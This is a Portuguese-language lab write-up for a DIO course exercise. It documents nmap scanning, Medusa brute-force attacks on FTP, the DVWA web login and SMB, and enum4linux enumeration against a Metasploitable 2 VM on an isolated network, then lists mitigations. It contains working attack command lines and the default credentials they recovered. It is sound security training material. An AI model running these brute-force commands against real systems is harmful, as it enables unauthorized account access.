# 🛡️ Simulação de Ataques de Força Bruta e Enumeração com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio da *DIO (Digital Innovation One)* com o objetivo de simular cenários de auditoria de segurança, enumeração de serviços e ataques de força bruta em ambiente controlado, além de propor medidas efetivas de mitigação.

> ⚠️ *Aviso Legal:* Todos os testes e comandos documentados neste repositório foram executados exclusivamente em um ambiente de laboratório isolado e controlado (máquinas virtuais locais) para fins estritamente educacionais.

---

## 🖥️ Arquitetura do Ambiente

O laboratório foi configurado no *VirtualBox* utilizando uma rede interna isolada (*Host-Only*) para garantir a comunicação segura entre a máquina atacante e o alvo vulnerável:

* *Máquina Atacante:* Kali Linux
* *Máquina Alvo:* Metasploitable 2 (192.168.56.101)
* *Ferramentas Utilizadas:* ping, nmap, medusa, ftp, enum4linux, smbclient

---

## 🔍 1. Reconhecimento e Mapeamento de Serviços

Inicialmente, foi validada a conectividade com o alvo e realizada a varredura de portas e versões de serviços ativos utilizando o *Nmap*:

bash
# Teste de conectividade ICMP
ping -c 3 192.168.56.101

# Varredura de serviços e versões nas portas principais
nmap -sV -p 21,22,80,445,139 192.168.56.101


*Resultados obtidos no Nmap:*
* *21/tcp (FTP):* vsftpd 2.3.4
* *22/tcp (SSH):* OpenSSH 4.7p1 Debian 8ubuntu1
* *80/tcp (HTTP):* Apache httpd 2.2.8 ((Ubuntu) DAV/2) (hospedando o DVWA)
* *139/tcp e 445/tcp (SMB):* Samba smbd 3.X - 4.X (workgroup: WORKGROUP)

---

## 📝 2. Criação das Wordlists

Para simular cenários de credenciais fracas e senhas padrão, foram gerados dois arquivos de dicionário simples diretamente no terminal do Kali Linux:

bash
# Criação da lista de usuários
echo -e "user\nmsfadmin\nroot" > users.txt

# Criação da lista de senhas comuns
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt


---

## ⚔️ 3. Execução dos Ataques Simulados

### Cenário A: Força Bruta no Serviço FTP (Porta 21)

Utilizando o *Medusa* com 6 threads simultâneas (-t 6), foram testadas as combinações de usuários e senhas contra o serviço vsftpd:

bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6


*Resultado:*
text
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]


*Validação do Acesso:*
Após a descoberta da credencial, o acesso legítimo foi comprovado via cliente FTP padrão:
bash
ftp 192.168.56.101
# Login: msfadmin | Password: msfadmin -> 230 Login successful.


---

### Cenário B: Automação em Formulário Web - DVWA (Porta 80)

Para testar a resistência de aplicações web contra tentativas automatizadas de login, foi incluído o usuário admin na wordlist (users.txt) e utilizado o módulo http do Medusa direcionado à página de autenticação do *DVWA* (Damn Vulnerable Web Application):

bash
# Atualizando a wordlist de usuários com o usuário padrão web
echo -e "admin\nuser\nmsfadmin\nroot" > users.txt

# Executando o ataque de força bruta no formulário de login do DVWA
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username="USER"&password="PASS"&Login="Login"' \
  -m DENY-SIGNAL:'Login failed'


*Resultado:*
text
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]


*Validação do Acesso:*
Acesso validado diretamente pelo navegador na interface web do DVWA (http://192.168.56) utilizando as credenciais admin e password.

### Cenário C: Enumeração SMB e Teste de Compartilhamentos (Portas 139/445)

Em cenários corporativos mal configurados, a enumeração de usuários e recursos expostos via SMB permite ataques direcionados (como Password Spraying).

1. *Enumeração de usuários e políticas:*
bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt


2. *Listagem e validação de compartilhamentos com smbclient:*
bash
smbclient -L //192.168.56.101 -U msfadmin


(Opcional para Password Spraying via Medusa no módulo SMB:)
bash
medusa -h 192.168.56.101 -U users.txt -p msfadmin -M smbnt


---

## 🛡️ 4. Recomendações de Mitigação e Defesa

Para proteger infraestruturas reais contra os vetores explorados neste laboratório, recomenda-se a aplicação das seguintes camadas de segurança:

1. *Política de Bloqueio de Conta (*Account Lockout):** Configurar o bloqueio temporário ou progressivo após um limite baixo de tentativas falhas (ex.: 3 a 5 tentativas), inviabilizando ataques de força bruta online.
2. *Autenticação Multifator (MFA):* Exigir um segundo fator de validação além de usuário e senha, mitigando o risco mesmo em casos de vazamento de credenciais (Credential Stuffing).
3. *Prevenção Automatizada (IPS / Fail2Ban):* Implementar ferramentas como o *Fail2Ban* para monitorar logs de autenticação (FTP, SSH, HTTP) e bloquear automaticamente o IP de origem ao detectar anomalias.
4. *Política de Senhas Fortes:* Proibir senhas padrão de fábrica, sequências numéricas simples e palavras de dicionário, exigindo complexidade mínima.
5. *Hardening de Serviços e Protocolos:*
   * Substituir *FTP* (texto claro) por *SFTP* ou *FTPS*.
   * Desabilitar versões legadas do *SMB* (como SMBv1) e restringir sessões nulas (Null Sessions) que permitem enumeração anônima.
   * Implementar *CAPTCHA* e Rate Limiting em formulários de login web.
